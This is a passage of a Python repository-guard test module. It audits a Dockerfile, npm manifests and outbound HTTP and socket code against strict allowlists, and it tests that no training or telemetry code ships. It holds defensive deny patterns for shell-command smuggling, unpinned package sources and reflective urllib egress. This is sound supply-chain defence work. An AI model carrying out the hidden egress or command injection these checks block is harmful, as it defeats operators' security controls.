    "node:26-slim@sha256:e6bedef217677b276c591795e169840edd9096dbf13f29df8ef8d1856b8820bc",
    "python:3.14-slim@sha256:9aaa474097d094040649f2162a627c0049b408f52138d980916788d80f04802f",
})
ALLOWED_DOCKERFILE_CMD: list[str] = [
    "uvicorn", "packages.spine.api.app:app", "--host", "0.0.0.0", "--port", "8000",
]
_ALLOWED_DOCKERFILE_PIP_SPEC_RE = re.compile(
    r"^[A-Za-z0-9_.\-]+(?:\[[A-Za-z0-9_,.\-]+\])?==[A-Za-z0-9_.+!\-]+$"
)
_DOCKER_SHELL_META_RE = re.compile(r"[;&|`<>]|\$\(")


def scan_dockerfile_pip(text: str, label: str = "Dockerfile") -> list[str]:
    """Audit `Dockerfile` against a closed positive allowlist of instructions,
    digest-pinned FROM base images, ENV keys, COPY stages, CMD, and RUN commands."""
    findings: list[str] = []
    for lineno, raw in enumerate(text.splitlines(), 1):
        stripped = raw.strip()
        if stripped.startswith("#"):
            m_esc = re.match(r"^#\s*escape\s*=\s*(\S+)", stripped, re.IGNORECASE)
            if m_esc and m_esc.group(1) != "\\":
                findings.append(f"{label}:{lineno}: custom Dockerfile escape directive `{m_esc.group(1)}` fails closed")
            if re.match(r"^#\s*syntax\s*=", stripped, re.IGNORECASE):
                findings.append(f"{label}:{lineno}: custom Dockerfile `# syntax=` frontend directive fails closed")
            continue
        if not stripped:
            continue
        if "<<" in stripped:
            findings.append(f"{label}:{lineno}: Dockerfile heredoc (`<<`) fails closed")

    declared_stages: set[str] = set()
    for instr in _dockerfile_instructions(text):
        parts = instr.split(None, 1)
        keyword = parts[0].upper()
        rest = parts[1].strip() if len(parts) > 1 else ""
        if keyword not in ALLOWED_DOCKERFILE_INSTRUCTIONS:
            findings.append(f"{label}: unallowlisted Dockerfile instruction `{keyword}` fails closed")
            continue
        if keyword == "FROM":
            from_toks = rest.split()
            img_toks = [t for t in from_toks if not t.startswith("--")]
            image = img_toks[0] if img_toks else ""
            if "@sha256:" not in image or image not in ALLOWED_DOCKERFILE_FROM_IMAGES:
                findings.append(
                    f"{label}: unallowlisted or unpinned Dockerfile `FROM {image}` fails closed")
            m_from = re.match(r"^.*\bAS\s+([A-Za-z0-9_.\-]+)\b", rest, re.IGNORECASE)
            if m_from:
                declared_stages.add(m_from.group(1).lower())
            continue
        if keyword == "CMD":
            try:
                cmd_val = json.loads(rest)
            except ValueError:
                cmd_val = None
            if cmd_val != ALLOWED_DOCKERFILE_CMD:
                findings.append(f"{label}: unallowlisted Dockerfile `CMD {rest[:120]}` fails closed")
            continue
        if keyword == "COPY":
            m_copy = re.search(r"--from=([^\s]+)", rest, re.IGNORECASE)
            if m_copy:
                stage = m_copy.group(1).strip("'\"").lower()
                if stage not in declared_stages:
                    findings.append(
                        f"{label}: `COPY --from={m_copy.group(1)}` references undeclared/external stage fails closed")
            continue
        if keyword == "ENV":
            try:
                env_toks = shlex.split(rest)
            except ValueError:
                findings.append(f"{label}: unparseable ENV instruction fails closed")
                continue
            for tok in env_toks:
                if "=" not in tok:
                    findings.append(f"{label}: non-`KEY=VAL` ENV token `{tok[:60]}` fails closed")
                    continue
                k = tok.split("=", 1)[0].strip().upper()
                if k not in ALLOWED_DOCKERFILE_ENV_KEYS:
                    findings.append(f"{label}: unallowlisted Dockerfile ENV key `{k}` fails closed")
            continue
        if keyword != "RUN":
            continue

        body = rest
        if body.startswith("[") or _DOCKER_SHELL_META_RE.search(body):
            findings.append(f"{label}: unallowlisted/complex Dockerfile RUN `{body[:120]}` fails closed")
            continue
        if body in ("npm ci", "npm run build"):
            continue
        if re.fullmatch(r"useradd\s+[A-Za-z0-9_\-./\s]+", body):
            continue
        try:
            toks = shlex.split(body)
        except ValueError:
            findings.append(f"{label}: unparseable Dockerfile RUN `{body[:120]}` fails closed")
            continue
        if len(toks) >= 4 and toks[:3] == ["pip", "install", "--no-cache-dir"]:
            for spec in toks[3:]:
                if not _ALLOWED_DOCKERFILE_PIP_SPEC_RE.match(spec):
                    findings.append(
                        f"{label}: unpinned or flagged pip install token `{spec[:120]}` fails closed")
                    continue
                norm = _norm_py_dep(spec)
                if _is_banned_py_dep(norm) or norm not in ALLOWED_DOCKERFILE_PIP_DEPS:
                    findings.append(f"{label}: unallowlisted/banned pip install `{spec}` fails closed")
        else:
            findings.append(f"{label}: unallowlisted Dockerfile RUN command `{body[:120]}` fails closed")
    return sorted(set(findings))


def _npm_alias_target(version_spec: str) -> str | None:
    if not isinstance(version_spec, str) or not version_spec.lower().startswith("npm:"):
        return None
    body = version_spec[4:].strip()
    if body.startswith("@"):
        parts = body.split("@")
        return ("@" + parts[1]).lower() if len(parts) >= 2 else body.lower()
    return body.split("@", 1)[0].lower()


_NPM_UNPINNED_SPEC_RE = re.compile(
    r"^(?:https?://|git\+|git://|github:|gitlab:|bitbucket:|file:)",
    re.IGNORECASE,
)


def _scan_npm_dep_map(deps: object, section: str, label: str, findings: list[str]) -> None:
    if isinstance(deps, list):
        for pkg in deps:
            if isinstance(pkg, str) and pkg.lower() in BANNED_JS_PACKAGES:
                findings.append(f"{label} [{section}]: banned ML/telemetry/LLM dependency `{pkg}`")
        return
    if not isinstance(deps, dict):
        return
    for pkg, spec in deps.items():
        pkg_name = pkg.split("@", 1)[0] if not pkg.startswith("@") else ("@" + pkg[1:].split("@", 1)[0])
        if pkg.lower() in BANNED_JS_PACKAGES or pkg_name.lower() in BANNED_JS_PACKAGES:
            findings.append(f"{label} [{section}]: banned ML/telemetry/LLM dependency `{pkg}`")
        if isinstance(spec, dict):
            _scan_npm_dep_map(spec, f"{section}.{pkg}", label, findings)
        elif isinstance(spec, str):
            alias_target = _npm_alias_target(spec)
            if alias_target is not None:
                findings.append(f"{label} [{section}]: `npm:` alias `{pkg}: {spec}` fails closed")
            if _NPM_UNPINNED_SPEC_RE.match(spec.strip()):
                findings.append(f"{label} [{section}]: unpinned URL/VCS/file npm spec `{pkg}: {spec}` fails closed")


ALLOWED_WEB_SCRIPTS: dict[str, str] = {
    "dev": "vite",
    "build": "tsc -b && vite build",
    "preview": "vite preview",
    "test": "vitest run --reporter=verbose",
}
ALLOWED_WEB_DEV_DEPS: frozenset[str] = frozenset({
    "@testing-library/dom",
    "@testing-library/react",
    "@types/react",
    "@types/react-dom",
    "@vitejs/plugin-react",
    "axe-core",
    "dom-accessibility-api",
    "jsdom",
    "typescript",
    "vite",
    "vitest",
})
FORBIDDEN_WEB_PKG_KEYS: frozenset[str] = frozenset({
    "optionalDependencies", "peerDependencies", "overrides", "resolutions",
    "workspaces", "bin", "bundleDependencies", "bundledDependencies",
})


def scan_package_json(text: str, label: str = "web/package.json") -> list[str]:
    findings: list[str] = []
    data = json.loads(text)
    for forbidden_key in sorted(FORBIDDEN_WEB_PKG_KEYS):
        if forbidden_key in data:
            findings.append(f"{label}: forbidden package.json section `{forbidden_key}` fails closed")
    for section in (
        "dependencies", "devDependencies", "optionalDependencies", "peerDependencies",
        "bundledDependencies", "bundleDependencies", "overrides", "resolutions",
    ):
        _scan_npm_dep_map(data.get(section), section, label, findings)
    runtime_deps = data.get("dependencies")
    if isinstance(runtime_deps, dict):
        for pkg in runtime_deps:
            if pkg not in ALLOWED_WEB_IMPORTS:
                findings.append(f"{label} [dependencies]: unallowlisted runtime npm dependency `{pkg}` fails closed")
    dev_deps = data.get("devDependencies")
    if isinstance(dev_deps, dict):
        for pkg in dev_deps:
            if pkg not in ALLOWED_WEB_DEV_DEPS:
                findings.append(f"{label} [devDependencies]: unallowlisted dev npm dependency `{pkg}` fails closed")
    if "scripts" in data:
        scripts = data.get("scripts")
        if not isinstance(scripts, dict) or scripts != ALLOWED_WEB_SCRIPTS:
            findings.append(
                f"{label} [scripts]: scripts must match exact audited allowlist {sorted(ALLOWED_WEB_SCRIPTS.items())}")
    return sorted(set(findings))


def scan_package_lock_json(text: str, label: str = "web/package-lock.json") -> list[str]:
    findings: list[str] = []
    data = json.loads(text)
    lfv = data.get("lockfileVersion")
    if not isinstance(lfv, int) or lfv < 2:
        findings.append(f"{label}: lockfileVersion must be >= 2 (got {lfv!r})")
    pkgs = data.get("packages")
    if not isinstance(pkgs, dict):
        findings.append(f"{label}: missing/invalid `packages` map fails closed")
        return sorted(set(findings))
    non_root = [(k, m) for k, m in pkgs.items() if k]
    if not non_root:
        findings.append(f"{label}: empty `packages` map fails closed")
        return sorted(set(findings))
    for key, meta in non_root:
        pkg_from_key = key.split("node_modules/")[-1]
        if pkg_from_key.lower() in BANNED_JS_PACKAGES:
            findings.append(f"{label}: banned ML/telemetry/LLM locked package `{pkg_from_key}`")
        if not isinstance(meta, dict):
            findings.append(f"{label}: non-object lockfile entry `{key}` fails closed")
            continue
        if meta.get("link") is True:
            findings.append(f"{label}: local symlink package (`link: true`) `{key}` fails closed")
        real_name = str(meta.get("name", "")).strip()
        if real_name.lower() in BANNED_JS_PACKAGES:
            findings.append(f"{label}: banned ML/telemetry/LLM aliased lock package `{real_name}`")
        resolved = str(meta.get("resolved", "")).strip()
        pkg_name = real_name or pkg_from_key
        expected_prefix = f"https://registry.npmjs.org/{pkg_name}/-/"
        if not resolved:
            findings.append(f"{label}: lockfile entry `{key}` missing `resolved` registry URL fails closed")
        elif not (resolved.startswith(expected_prefix) and resolved.endswith(".tgz")):
            findings.append(
                f"{label}: lockfile `resolved` URL `{resolved[:120]}` does not match "
                f"registry tarball `{expected_prefix}*.tgz`")
        else:
            tail = resolved[len(expected_prefix):]
            if "/" in tail or ".." in tail:
                findings.append(
                    f"{label}: lockfile `resolved` URL `{resolved[:120]}` contains path traversal in filename")
    return sorted(set(findings))


# ── Non-model outbound seam AST auditors (`canary62.py`, `alert_port.py`) ─────

def _audit_canary62_source(source: str, relpath: str = "evals/tranche/canary62.py") -> list[str]:
    """Closed AST-shape audit of `canary62.py`: GET-only `https://api.fireworks.ai/inference/v1/models`
    with exact single-store/single-load `req` binding (no aliasing, no `.__dict__`, no `setattr`,
    no `build_opener`, and no aliased `urlopen`)."""
    findings: list[str] = []
    tree = ast.parse(source, filename=relpath)
    env = _collect_string_env(tree)
    call_funcs: dict[int, ast.Call] = {
        id(n.func): n for n in ast.walk(tree) if isinstance(n, ast.Call)
    }
    attr_values: set[int] = {
        id(n.value) for n in ast.walk(tree) if isinstance(n, ast.Attribute)
    }

    urllib_aliases: set[str] = {"urllib"}
    urllib_req_aliases: set[str] = {"urllib.request"}
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            for a in node.names:
                if a.name == "urllib":
                    urllib_aliases.add(a.asname or "urllib")
                elif a.name == "urllib.request":
                    urllib_req_aliases.add(a.asname or "urllib.request")
        elif isinstance(node, ast.ImportFrom) and (node.module or "") in ("urllib", "urllib.request"):
            findings.append(f"{relpath}:{node.lineno}: unallowlisted `from {node.module} import ...`")
        if isinstance(node, ast.Attribute) and node.attr in (
            "__dict__", "__setattr__", "__getattribute__",
            "build_opener", "urlretrieve", "OpenerDirector", "install_opener",
            "HTTPHandler", "HTTPSHandler",
        ):
            findings.append(f"{relpath}:{node.lineno}: forbidden reflection/urllib attribute `{node.attr}`")
        if isinstance(node, ast.Name) and node.id in ("setattr", "getattr", "vars"):
            findings.append(f"{relpath}:{node.lineno}: forbidden reflection builtin `{node.id}`")

    req_assigns: list[tuple[ast.Assign, str]] = []
    req_attr_nodes: list[ast.Attribute] = []
    urlopen_attr_nodes: list[ast.Attribute] = []
    for node in ast.walk(tree):
        if isinstance(node, ast.Name) and node.id in (urllib_aliases | urllib_req_aliases):
            if id(node) not in attr_values:
                findings.append(f"{relpath}:{node.lineno}: bare `urllib` module reference `{node.id}` fails closed")
        if isinstance(node, ast.Attribute):
            dotted = _dotted_name(node) or ""
            base = _dotted_name(node.value) or ""
            if base in urllib_aliases and node.attr == "request" and id(node) not in attr_values:
                findings.append(f"{relpath}:{node.lineno}: bare `urllib.request` alias reference fails closed")
            if base in urllib_req_aliases or any(base == f"{u}.request" for u in urllib_aliases):
                if node.attr == "Request":
                    req_attr_nodes.append(node)
                    if id(node) not in call_funcs:
                        findings.append(f"{relpath}:{node.lineno}: `urllib.request.Request` must be called directly")
                elif node.attr == "urlopen":
                    urlopen_attr_nodes.append(node)
                    if id(node) not in call_funcs:
                        findings.append(f"{relpath}:{node.lineno}: `urllib.request.urlopen` must be called directly (no aliasing)")
                else:
                    findings.append(f"{relpath}:{node.lineno}: unallowlisted `urllib.request.{node.attr}`")
            elif base in urllib_aliases and node.attr != "request":
                findings.append(f"{relpath}:{node.lineno}: unallowlisted `urllib.{node.attr}`")
            elif dotted.endswith(".urlopen") and node not in urlopen_attr_nodes:
                findings.append(f"{relpath}:{node.lineno}: unallowlisted `.urlopen` reference `{dotted}`")

    for node in ast.walk(tree):
        if isinstance(node, ast.Assign) and isinstance(node.value, ast.Call):
            if isinstance(node.value.func, ast.Attribute) and node.value.func in req_attr_nodes:
                call = node.value
                urls = _resolve_strings(call.args[0], env) if call.args else set()
                if urls != {"https://api.fireworks.ai/inference/v1/models"}:
                    findings.append(f"{relpath}:{node.lineno}: unexpected Request URL {sorted(urls)}")
                if len(call.args) > 1:
                    findings.append(f"{relpath}:{node.lineno}: positional data arg in Request")
                for kw in call.keywords:
                    if kw.arg == "data":
                        findings.append(f"{relpath}:{node.lineno}: POST data kwarg in Request")
                    elif kw.arg == "method" and _resolve_strings(kw.value, env) != {"GET"}:
                        findings.append(f"{relpath}:{node.lineno}: non-GET method in Request")
                    elif kw.arg == "headers":
                        if not isinstance(kw.value, ast.Dict) or any(k is None for k in kw.value.keys):
                            findings.append(f"{relpath}:{node.lineno}: Request `headers=` must be a plain dict literal")
                        else:
                            for k_node in kw.value.keys:
                                k_vals = _resolve_strings(k_node, env)
                                if not k_vals or not (k_vals <= {"Authorization"}):
                                    findings.append(
                                        f"{relpath}:{node.lineno}: unallowlisted Request header key {sorted(k_vals)}")
                    elif kw.arg not in ("headers", "method"):
                        findings.append(f"{relpath}:{node.lineno}: unallowlisted Request kwarg `{kw.arg}`")
                if len(node.targets) == 1 and isinstance(node.targets[0], ast.Name):
                    req_assigns.append((node, node.targets[0].id))
                else:
                    findings.append(f"{relpath}:{node.lineno}: Request must bind to a single variable")

    if len(req_attr_nodes) != 1 or len(req_assigns) != 1:
        findings.append(f"{relpath}: expected exactly 1 audited Request assignment, found {len(req_assigns)}")
    if len(urlopen_attr_nodes) != 1 or id(urlopen_attr_nodes[0]) not in call_funcs:
        findings.append(f"{relpath}: expected exactly 1 direct urlopen call, found {len(urlopen_attr_nodes)}")

    if len(req_assigns) == 1 and len(urlopen_attr_nodes) == 1 and id(urlopen_attr_nodes[0]) in call_funcs:
        req_assign, req_var = req_assigns[0]
        u_call = call_funcs[id(urlopen_attr_nodes[0])]
        enclosing_fns = _enclosing_func_map(tree)
        req_fn = enclosing_fns.get(id(req_assign))
        u_fn = enclosing_fns.get(id(u_call))
        if req_fn is None or req_fn is not u_fn:
            findings.append(
                f"{relpath}:{u_call.lineno}: Request assignment and urlopen call must share the same enclosing function")
        else:
            if req_assign not in req_fn.body:
                findings.append(
                    f"{relpath}:{req_assign.lineno}: Request assignment must be unconditional in function body")
            else:
                req_idx = req_fn.body.index(req_assign)
                u_idx = next(
                    (idx for idx, stmt in enumerate(req_fn.body)
                     if any(desc is u_call for desc in ast.walk(stmt))),
                    -1,
                )
                if u_idx <= req_idx:
                    findings.append(
                        f"{relpath}:{u_call.lineno}: Request assignment must precede urlopen in function body")
        for node in ast.walk(tree):
            if isinstance(node, ast.arg) and node.arg == req_var:
                findings.append(f"{relpath}:{node.lineno}: function parameter shadowing audited `{req_var}` forbidden")
        if len(u_call.args) != 1 or not isinstance(u_call.args[0], ast.Name) or u_call.args[0].id != req_var:
            findings.append(f"{relpath}:{u_call.lineno}: urlopen must pass only audited `{req_var}`")
        for kw in u_call.keywords:
            if kw.arg != "timeout":
                findings.append(f"{relpath}:{u_call.lineno}: unallowlisted urlopen kwarg `{kw.arg}`")
        # Closed variable-use check: `req_var` may ONLY be stored at `req_assign.targets[0]`
        # and loaded at `u_call.args[0]` — mathematically forbids aliasing or any mutation!
        for node in ast.walk(tree):
            if isinstance(node, ast.Name) and node.id == req_var:
                if isinstance(node.ctx, ast.Store):
                    if node is not req_assign.targets[0]:
                        findings.append(f"{relpath}:{node.lineno}: rebinding audited `{req_var}` forbidden")
                elif isinstance(node.ctx, ast.Load):
                    if not u_call.args or node is not u_call.args[0]:
                        findings.append(
                            f"{relpath}:{node.lineno}: audited `{req_var}` may only be passed directly to `urlopen`")
                else:
                    findings.append(f"{relpath}:{node.lineno}: deleting audited `{req_var}` forbidden")
    return sorted(set(findings))


def _audit_alert_port_source(source: str, relpath: str = "packages/spine/operations/alert_port.py") -> list[str]:
    """Closed AST-shape audit of `alert_port.py`: every `socket` module access must be
    directly `socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)` (no aliasing, no `fromfd`,
    no `AF_INET`/`AF_INET6`, no `create_connection`, no reflection)."""
    findings: list[str] = []
    tree = ast.parse(source, filename=relpath)
    call_funcs: dict[int, ast.Call] = {
        id(n.func): n for n in ast.walk(tree) if isinstance(n, ast.Call)
    }
    attr_values: set[int] = {
        id(n.value) for n in ast.walk(tree) if isinstance(n, ast.Attribute)
    }
    socket_aliases: set[str] = {"socket"}

    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            for a in node.names:
                if a.name == "socket":
                    socket_aliases.add(a.asname or "socket")
        elif isinstance(node, ast.ImportFrom) and node.module == "socket":
            findings.append(f"{relpath}:{node.lineno}: unallowlisted `from socket import ...`")
        if isinstance(node, ast.Attribute) and node.attr in ("__dict__", "__setattr__", "__getattribute__", "__class__"):
            findings.append(f"{relpath}:{node.lineno}: forbidden reflection attribute `{node.attr}`")
        if isinstance(node, ast.Name) and node.id in ("setattr", "getattr", "vars", "type"):
            findings.append(f"{relpath}:{node.lineno}: forbidden reflection builtin `{node.id}`")

    valid_af_unix = {f"{a}.AF_UNIX" for a in socket_aliases}
    valid_sock_stream = {f"{a}.SOCK_STREAM" for a in socket_aliases}
    valid_ctors = 0
    for node in ast.walk(tree):
        if isinstance(node, ast.arg) and node.arg in socket_aliases:
            findings.append(f"{relpath}:{node.lineno}: parameter shadowing `socket` alias `{node.arg}` fails closed")
        if isinstance(node, ast.Name) and node.id in socket_aliases:
            if id(node) not in attr_values:
                findings.append(f"{relpath}:{node.lineno}: bare `socket` module reference `{node.id}` fails closed")
        if isinstance(node, ast.Attribute) and isinstance(node.value, ast.Name) and node.value.id in socket_aliases:
            if isinstance(node.ctx, (ast.Store, ast.Del)):
                findings.append(f"{relpath}:{node.lineno}: mutating/deleting `socket.{node.attr}` fails closed")
            if node.attr not in ("socket", "AF_UNIX", "SOCK_STREAM"):
                findings.append(f"{relpath}:{node.lineno}: unallowlisted `socket.{node.attr}` fails closed")
            elif node.attr == "socket":
                if id(node) not in call_funcs:
                    findings.append(f"{relpath}:{node.lineno}: `socket.socket` must be called directly (no aliasing)")
                else:
                    call = call_funcs[id(node)]
                    if (
                        len(call.args) != 2
                        or call.keywords
                        or (_dotted_name(call.args[0]) or "") not in valid_af_unix
                        or (_dotted_name(call.args[1]) or "") not in valid_sock_stream
                    ):
                        findings.append(
                            f"{relpath}:{node.lineno}: `socket.socket(...)` must be strictly `(AF_UNIX, SOCK_STREAM)`")
                    else:
                        valid_ctors += 1
    if valid_ctors < 1:
        findings.append(f"{relpath}: expected at least 1 audited `socket.socket(AF_UNIX, SOCK_STREAM)` call")
    return sorted(set(findings))


# ── Tree walkers (scoped to named shipped folders) ───────────────────────────

def iter_non_test_python(base: pathlib.Path, repo_root: pathlib.Path = REPO) -> list[tuple[pathlib.Path, str]]:
    out: list[tuple[pathlib.Path, str]] = []
    for path in sorted(base.rglob("*.py")):
        rel_parts = path.relative_to(repo_root).parts
        if "tests" in rel_parts or "__pycache__" in rel_parts:
            continue
        out.append((path, "/".join(rel_parts)))
    return out


def iter_non_test_web(base: pathlib.Path, repo_root: pathlib.Path = REPO) -> list[tuple[pathlib.Path, str]]:
    out: list[tuple[pathlib.Path, str]] = []
    exts = {".ts", ".tsx", ".js", ".jsx", ".mjs", ".cjs"}
    for path in sorted(base.rglob("*")):
        if not path.is_file() or path.suffix not in exts:
            continue
        name = path.name
        if ".test." in name or ".spec." in name or ".fixture." in name:
            continue
        rel = "/".join(path.relative_to(repo_root).parts)
        out.append((path, rel))
    return out


def scan_packages_tree(repo_root: pathlib.Path = REPO) -> list[str]:
    """Scan ALL non-test Python modules under `packages/` (matching `Dockerfile`'s `COPY packages/`)."""
    findings: list[str] = []
    pkg_dir = repo_root / "packages"
    files = iter_non_test_python(pkg_dir, repo_root)
    if not files:
        return [f"{pkg_dir}: no non-test Python files found (refusing vacuous pass)"]
    for path, rel in files:
        findings.extend(
            scan_python_source(
                path.read_text(encoding="utf-8"),
                rel,
                allowed_top_level=ALLOWED_PACKAGES_TOPLEVEL_IMPORTS,
                allowed_sensitive=ALLOWED_PACKAGES_SENSITIVE_IMPORTS,
                allowed_outbound=ALLOWED_SPINE_OUTBOUND_MODULES,
                check_dataset_exports=True,
                enforce_model_call_seams=True,
                fail_on_unresolvable_dynamic_import=True,
                forbid_test_imports=True,
            )
        )
    return sorted(set(findings))


#: Alias kept for backwards-compatible callers/tests; scans ALL shipped `packages/`.
scan_spine_tree = scan_packages_tree


def scan_evals_tree(repo_root: pathlib.Path = REPO) -> list[str]:
    findings: list[str] = []
    evals_dir = repo_root / "evals"
    files = iter_non_test_python(evals_dir, repo_root)
    if not files:
        return [f"{evals_dir}: no Python files found (refusing vacuous pass)"]
    for path, rel in files:
        findings.extend(
            scan_python_source(
                path.read_text(encoding="utf-8"),
                rel,
                allowed_top_level=ALLOWED_EVALS_TOPLEVEL_IMPORTS,
                allowed_sensitive=ALLOWED_EVALS_SENSITIVE_IMPORTS,
                allowed_outbound=ALLOWED_EVALS_OUTBOUND_MODULES,
                check_dataset_exports=True,
                enforce_model_call_seams=True,
                fail_on_unresolvable_dynamic_import=True,
                forbid_test_imports=False,
                allowed_spec_from_file=ALLOWED_EVALS_SPEC_FROM_FILE,
                allowed_dataset_literals=ALLOWED_EVALS_DATASET_LITERALS,
            )
        )
    return sorted(set(findings))


def scan_web_tree(repo_root: pathlib.Path = REPO) -> list[str]:
    findings: list[str] = []
    web_src = repo_root / "web" / "src"
    files = iter_non_test_web(web_src, repo_root)
    if not files:
        return [f"{web_src}: no non-test web source files found (refusing vacuous pass)"]
    for path, rel in files:
        findings.extend(scan_js_source(path.read_text(encoding="utf-8"), rel))
    index_html = repo_root / "web" / "index.html"
    if index_html.is_file():
        findings.extend(scan_index_html(index_html.read_text(encoding="utf-8"), "web/index.html"))
    return sorted(set(findings))


def _walk_json_keys(obj, path: str = "$") -> list[tuple[str, str, object]]:
    found: list[tuple[str, str, object]] = []
    if isinstance(obj, dict):
        for k, v in obj.items():
            sub = f"{path}.{k}"
            found.append((sub, str(k), v))
            found.extend(_walk_json_keys(v, sub))
    elif isinstance(obj, list):
        for idx, item in enumerate(obj):
            found.extend(_walk_json_keys(item, f"{path}[{idx}]"))
    return found


# ── Live Repo Guard Tests (Invariants A, B, C, D + Real-Transport Wire Proof) ─

class NoSilentModelTrainingRepoTest(unittest.TestCase):
    """Whole-repository guards proving 3_Engineering.md §7 holds on this tree."""

    def test_invariant_a_and_d_packages_has_zero_training_telemetry_or_dataset_exports(self):
        findings = scan_packages_tree(REPO)
        self.assertEqual(
            findings, [],
            "packages/ must contain zero ML training/fine-tuning/RLHF/"
            "telemetry code, unallowlisted outbound HTTP calls, or person-data "
            "dataset exports:\n" + "\n".join(findings),
        )

    def test_invariant_a_evals_has_zero_training_fine_tuning_or_telemetry(self):
        findings = scan_evals_tree(REPO)
        self.assertEqual(
            findings, [],
            "evals/ must contain zero ML training/fine-tuning/RLHF/telemetry "
            "code, unallowlisted dynamic imports, or dataset exports:\n" + "\n".join(findings),
        )

    def test_invariant_a_web_src_and_index_html_have_zero_training_or_external_egress(self):
        findings = scan_web_tree(REPO)
        self.assertEqual(
            findings, [],
            "web/src/ and web/index.html must contain zero ML/telemetry/LLM SDK "
            "imports, training endpoints, external URLs, or data-sharing flags:\n"
            + "\n".join(findings),
        )

    def test_invariant_b_router_providers_match_closed_inference_allowlist(self):
        actual = {
            name: (spec.host, spec.port, spec.path, spec.wire)
            for name, spec in understand_router.PROVIDERS.items()
        }
        self.assertEqual(
            actual, ALLOWED_PROVIDER_SPECS,
            "understand.router.PROVIDERS widened or altered without updating "
            "the audited inference-only egress allowlist",
        )
        for name, spec in understand_router.PROVIDERS.items():
            self.assertIn(
                spec.path, ALLOWED_MODEL_INFERENCE_PATHS,
                f"provider {name!r} targets unallowlisted path {spec.path!r}",
            )
            self.assertEqual(spec.port, 443, f"provider {name!r} must use HTTPS port 443")
        self.assertEqual(understand_provider._PATH, "/v1/messages")

        router_src = (REPO / "packages" / "spine" / "understand" / "router.py").read_text(encoding="utf-8")
        self.assertIn("T0-fictional", router_src)
        self.assertIn("trains on inputs by default", router_src)

    def test_invariant_b_live_provider_factories_through_real_stream_call_wire(self):
        """Drive `router.build_call` through the REAL `client.stream_call`
        (patching ONLY `http.client.HTTPConnection` / `HTTPSConnection` at the
        lowest stdlib seam — zero network) and assert strict header allowlists
        and recursive JSON-body allowlists across all providers + reasoning_effort."""
        captured: list[dict] = []

        class _FakeSocket:
            def settimeout(self, _t):
                pass

            def shutdown(self, _how):
                pass

        class _FakeResponse:
            status = 200

            def __init__(self, lines: list[bytes]):
                self._iter = iter(lines)

            def readline(self, _limit: int = -1) -> bytes:
                return next(self._iter, b"")

        class _FakeConn:
            def __init__(self, host, port, timeout=None):
                self.host = host
                self.port = port
                self.sock = _FakeSocket()
                self._path = ""
                self._body_obj = {}

            def connect(self):
                pass

            def request(self, method, path, body=None, headers=None):
                self._path = path
                parsed = json.loads(body) if isinstance(body, (str, bytes)) else {}
                self._body_obj = parsed
                captured.append({
                    "host": self.host,
                    "port": self.port,
                    "method": method,
                    "path": path,
                    "headers": dict(headers or {}),
                    "body": parsed,
                })

            def getresponse(self):
                model = self._body_obj.get("model", "fictional-model-v0")
                if self._path == "/v1/messages":
                    frames = [
                        json.dumps({"type": "message_start", "message": {
                            "model": model,
                            "usage": {"input_tokens": 10, "output_tokens": 2},
                        }}),
                        json.dumps({"type": "content_block_delta",
                                    "delta": {"type": "text_delta", "text": '{"ok": true}'}}),
                        json.dumps({"type": "message_delta",
                                    "delta": {"stop_reason": "end_turn"},
                                    "usage": {"output_tokens": 5}}),
                        json.dumps({"type": "message_stop"}),
                    ]
                else:
                    frames = [
                        json.dumps({
                            "model": model,
                            "choices": [{"delta": {"content": '{"ok": true}'}}],
                            "usage": {"prompt_tokens": 10, "completion_tokens": 5},
                        }),
                        "[DONE]",
                    ]
                return _FakeResponse([f"data: {f}\n".encode("utf-8") for f in frames])

            def close(self):
                pass

        sample_prompt = Prompt(
            system="Standing instruction for fictional campus check.",
            user="The east elevator in Aspen Hall is stopped on floor 3.",
        )

        with (
            mock.patch.object(http.client, "HTTPConnection", _FakeConn),
            mock.patch.object(http.client, "HTTPSConnection", _FakeConn),
        ):
            cases = [
                (prov_name, None) for prov_name in understand_router.PROVIDERS
            ] + [("fireworks", "medium")]
            for prov_name, effort in cases:
                spec = understand_router.PROVIDERS[prov_name]
                with mock.patch.dict(os.environ, {spec.key_env: "fictional-test-token-for-audit"}):
                    call_fn = understand_router.build_call(
                        provider=prov_name,
                        model="fictional-model-v0",
                        first_progress_seconds=4.0,
                        hard_timeout_seconds=30.0,
                        max_tokens=256,
                        host="127.0.0.1",
                        port=18080,
                        tls=False,
                        reasoning_effort=effort,
                    )
                res = call_fn("u1", sample_prompt, lambda: None)
                self.assertEqual(res.output, {"ok": True})

        self.assertEqual(len(captured), len(understand_router.PROVIDERS) + 1)
        for item in captured:
            self.assertEqual(item["method"], "POST")
            self.assertIn(item["path"], ALLOWED_MODEL_INFERENCE_PATHS)
            hdr_keys = {k.lower() for k in item["headers"]}
            is_anthropic = item["path"] == "/v1/messages"
            expected_hdrs = (
                ALLOWED_ANTHROPIC_HEADER_KEYS if is_anthropic else ALLOWED_OPENAI_COMPAT_HEADER_KEYS
            )
            self.assertEqual(
                hdr_keys, expected_hdrs,
                f"wire headers drifted from strict allowlist: got {hdr_keys}, expected {expected_hdrs}",
            )
            body_keys = set(item["body"].keys())
            allowed_body = (
                ALLOWED_ANTHROPIC_BODY_KEYS if is_anthropic else ALLOWED_OPENAI_COMPAT_BODY_KEYS
            )
            self.assertTrue(
                body_keys <= allowed_body,
                f"unexpected wire body keys: {body_keys - allowed_body}",
            )
            for jpath, key, _val in _walk_json_keys(item["body"]):
                k_low = key.lower()
                self.assertNotEqual(k_low, "store", f"nested `store` key in wire JSON at {jpath}")
                self.assertNotIn(
                    k_low, BANNED_TRAINING_KEYS,
                    f"nested banned training key `{key}` in wire JSON at {jpath}",
                )

    def test_invariant_b_pipeline_retains_outbound_pii_guard_before_model_calls(self):
        pipeline_path = REPO / "packages" / "spine" / "understand" / "pipeline.py"
        tree = ast.parse(pipeline_path.read_text(encoding="utf-8"), filename=str(pipeline_path))
        calls = [
            node.lineno
            for node in ast.walk(tree)
            if isinstance(node, ast.Call) and _dotted_name(node.func) == "assert_no_person_data"
        ]
        self.assertGreaterEqual(
            len(calls), 2,
            "understand/pipeline.py must continue calling assert_no_person_data "
            "before prompts reach any model provider",
        )

    def test_invariant_b_canary62_probe_targets_models_get_only(self):
        canary_path = REPO / "evals" / "tranche" / "canary62.py"
        findings = _audit_canary62_source(canary_path.read_text(encoding="utf-8"))
        self.assertEqual(findings, [], "\n".join(findings))

    def test_invariant_b_non_model_outbound_seams_stay_pinned_to_narrow_destinations(self):
